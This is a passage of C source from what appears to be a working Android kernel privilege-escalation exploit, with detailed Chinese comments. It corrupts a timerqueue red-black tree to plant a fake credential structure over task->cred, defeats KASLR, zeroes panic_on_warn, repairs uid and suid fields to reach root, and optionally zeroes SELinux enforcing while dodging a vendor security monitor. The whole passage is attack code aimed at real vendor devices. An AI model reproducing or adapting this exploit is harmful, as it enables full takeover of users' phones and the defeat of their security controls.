        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] plant attempt %d/3\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("no successful plant");
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        /*
         * The self-parent erase takes the RB_EMPTY_NODE WARN; the target
         * kernel keeps panic_on_warn at 0.  The sysctl is only readable after
         * SELinux is off, so the WARN cannot be gated before this plant.
         *
         * Point task->cred at the reclaimed page.  The fake cred starts at
         * the stale node address; rb_erase dirties uid/gid with the target,
         * so one zero write repairs them.  suid/sgid keep the rb_left
         * target; the fake cred's full CAP_SETUID and euid 0 make that
         * irrelevant for the fork/exec handoff.
         */
        if (!g_slide)
        {
            int rc = probe_slide(raw, &g_slide);

            if (rc == 0)
                logf("[+] slide=%#llx (probe)\n", g_slide);
            else
            {
                /*
                 * 探针失败时回退到完整 plant：run_plant 内部也会算 slide。
                 * 用一个零写目标把它跑起来，写的是我们自己的页，无害。
                 */
                struct plant_res pr;
                int a;

                g_slide = 0;
                memset(&pr, 0, sizeof(pr));
                for (a = 0; a < 3 && !g_slide; a++)
                    run_plant(0, a + 1, 3, &pr, raw);
                if (g_slide)
                    logf("[+] slide=%#llx (probe fallback)\n", g_slide);
            }
        }
        if (!g_slide)
            park_forever("no KASLR slide");
        /*
         * 顺序是关键，不能调换：
         *
         *   ① panic_on_warn —— 必须**早于** fake cred。
         *      fake cred 的 payload 把 parent 写成 node 自身（pc == node），
         *      这是唯一能让 timerqueue 清理循环自然结束的形状，代价是
         *      timerqueue_del 开头的 WARN_ON_ONCE(RB_EMPTY_NODE) 一定会触发。
         *      panic_on_warn=1 时那一下当场 panic。
         *   ② fake cred —— 叠在 node 上，把 task->cred 指过去
         *   ③ uid/euid 修补 —— rb_erase 会用 target 弄脏 uid/gid
         *   ④ selinux 清零 —— **必须最后**，见下面的说明
         */
        /*
         * 读不到（shell 域没有 /proc/sys/kernel/panic_on_warn 权限）时按
         * "可能是开的"处理，照样清零 —— 清零一个本来就是 0 的 sysctl 无害，
         * 但漏清一个 1 就是必崩。
         */
        {
            const char *skip = getenv("TIMER_FORCE_PANIC_STAGE");
            int pow = read_panic_on_warn();

            /*
             * 这一步不能省：fake cred 的 payload 把 parent 写成 node 自身，
             * timerqueue_del 开头的 WARN_ON_ONCE(RB_EMPTY_NODE) 必然触发，
             * panic_on_warn=1 时当场 panic。
             *
             * 地址可信度已用真实 boot.img 验证：用 tools/extract 对
             * /root/boot-rodin.img 重新推导，得到的 panic_on_warn /
             * selinux_state / root_user 等全部与 kbuilds 里的值逐字节相同。
             * 之前按 OPPO 那份 conf 怀疑它偏移是错的 —— 不是同一个厂商、
             * 不是同一个 build，不能拿来当基准。
             *
             * pow == -1 表示读不到（shell 域没权限），不代表它是 1；
             * 这种情况照样清零：清一个本来就是 0 的无害，漏清一个 1 必崩。
             *
             * TIMER_FORCE_PANIC_STAGE=0 可关闭（对照用）。
             */
            if (!skip || strcmp(skip, "1"))
                logf("[!] skip panic_on_warn zero-write (would poison "
                     "timerqueue root; set TIMER_FORCE_PANIC_STAGE=1 to enable)\n");
            else if (pow != 0 && PANIC_ON_WARN_STATIC)
            {
                if (stage_write(PANIC_ON_WARN_STATIC + g_slide, 0,
                                "panic_on_warn", raw, NULL))
                    logf("[!] panic_on_warn write failed, continuing\n");
                else if (pow < 0)
                    logf("[+] panic_on_warn zero-written (value unreadable)\n");
                else
                    logf("[+] panic_on_warn cleared (was %d)\n", pow);
            }
        }
        /*
         * 只做 fake_cred，先不碰任何零写步骤。
         *
         * 从内核源码确认（linux v6.6 rbtree_augmented.h）：
         *   __rb_change_child(old, new, parent, root)
         *     parent = node->__rb_parent_color & ~3
         *     if (parent) { if (parent->rb_left == old) parent->rb_left = new;
         *                   else                        parent->rb_right = new; }
         *     else          root->rb_node = new;
         *
         * 零写（parent=0）会把 timerqueue 的 root->rb_node 改成目标地址，
         * 之后任何 rb_first_cached / rb_erase 都可能把它当 rb_node 解引用。
         * 我们崩在 `hit=1` 之后正是这个原因：panic_on_warn 的零写污染了
         * timerqueue，紧接着 fake_cred 还要用同一个 timerqueue。
         *
         * fake_cred 用 parent=node（RB_EMPTY_NODE），rb_next 立刻返回 NULL，
         * 清理循环自然结束，不污染 root —— 这是唯一干净的一步，所以先只跑它。
         *
         * 如果 panic_on_warn 实际是 0（很可能：sysctl 读不到只是因为 shell 域
         * 没权限），WARN_ON_ONCE 不会 panic，这一步就能直接拿到 root。
         */
        if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                        raw, &fc))
            park_forever("fake cred write failed");
        logf("[+] fake cred A=%#llx selinux_state=%#llx\n", fc.A,
             SELINUX_STATE_STATIC + g_slide);
        /*
         * fake_uid 也是零写，同样会把 timerqueue 的 root 改成目标地址。
         * 但它的目标是 fake cred 页内部（我们自己刚回收的那一页），
         * 所以污染的是我们自己的页，不影响内核 timerqueue —— 而且 rb_erase
         * 本来就会用 target 弄脏 uid/gid，这一步是修补。
         *
         * 保持执行，但失败不再 park：宁可带着脏 uid 继续，也不要卡死。
         */
        if (stage_write(fc.A + CRED_UID_OFF, 0, "fake_uid", raw, NULL))
            logf("[!] fake uid fix failed, continuing\n");
        /*
         * 补 suid/sgid（cred+0x10）。
         *
         * payload 的 off+0x10 同时承担两个角色：
         *   - rb_node.rb_right  -> __rb_change_child 的 child，被写成 A（task->cred）
         *   - cred.suid/sgid    -> 留在页里的值是 target（一个内核指针）
         *
         * 原注释以为 rb_erase 弄脏的是 uid/gid，实际弄脏的是 suid/sgid：
         * uid/gid 在 off+0x08，那里 memset 为 0，本来就没问题。
         * suid/sgid 变成内核指针后，setuid 类检查会认为「要切换到某个 uid」，
         * 非 root 时直接失败；留着不修，子进程拿不到干净的 uid=0。
         *
         * BTF 实测：uid@0x8 gid@0xc suid@0x10 sgid@0x14 euid@0x18 egid@0x1c。
         */
        if (stage_write(fc.A + 0x10, 0, "fake_suid", raw, NULL))
            logf("[!] fake suid/sgid fix failed, continuing\n");
        if (CRED_UID_OFF == 4 &&
            stage_write(fc.A + 0x14, 0, "fake_euid", raw, NULL))
            logf("[!] fake euid fix failed, continuing\n");
        /*
         * SELinux 清零放最后，而且默认**不做**。
         *
         * 两个理由，都是实测/参考实现给的：
         *
         * 1. fake cred 的 security blob 四个 sid 已经写成 SECINITSID_KERNEL
         *    （kernel 域），进程换 cred 之后本身就是 kernel 域，不依赖全局
         *    permissive。关 enforcing 不是必需的。
         *
         * 2. HyperOS/ColorOS 的安全监控（safecenter）会把「enforcing 被改」
         *    判定为破坏，十几秒内强制重启。放在最前面等于开局就把这个
         *    计时器点着，后面几个 plant 还没做完系统就重启了 —— 这正是
         *    日志停在 selinux 那一步就重启的原因。
         *
         * 所以只有在明确检测到仍处于 enforcing、且用户显式要求时才写。
         * 环境变量 TIMER_FORCE_SELINUX=1 打开。
         */
        {
            const char *force = getenv("TIMER_FORCE_SELINUX");
            int enf = selinux_enforcing();

            if (enf == 0)
                logf("[+] selinux already permissive; skipping that plant\n");
            else if (!force || strcmp(force, "1"))
                logf("[!] keep enforcing=%d, rely on fake blob's kernel sid "
                     "(set TIMER_FORCE_SELINUX=1 to override)\n", enf);
            else if (stage_write(SELINUX_STATE_STATIC + g_slide - 7, 0,
                                 "selinux", raw, NULL))
                logf("[!] selinux write failed (rmmod may be blocked)\n");
            else
                logf("[+] selinux after write: enforce=%d\n",
                     selinux_enforcing());
        }
    }
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_fake_stage)
        hold_forever();
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
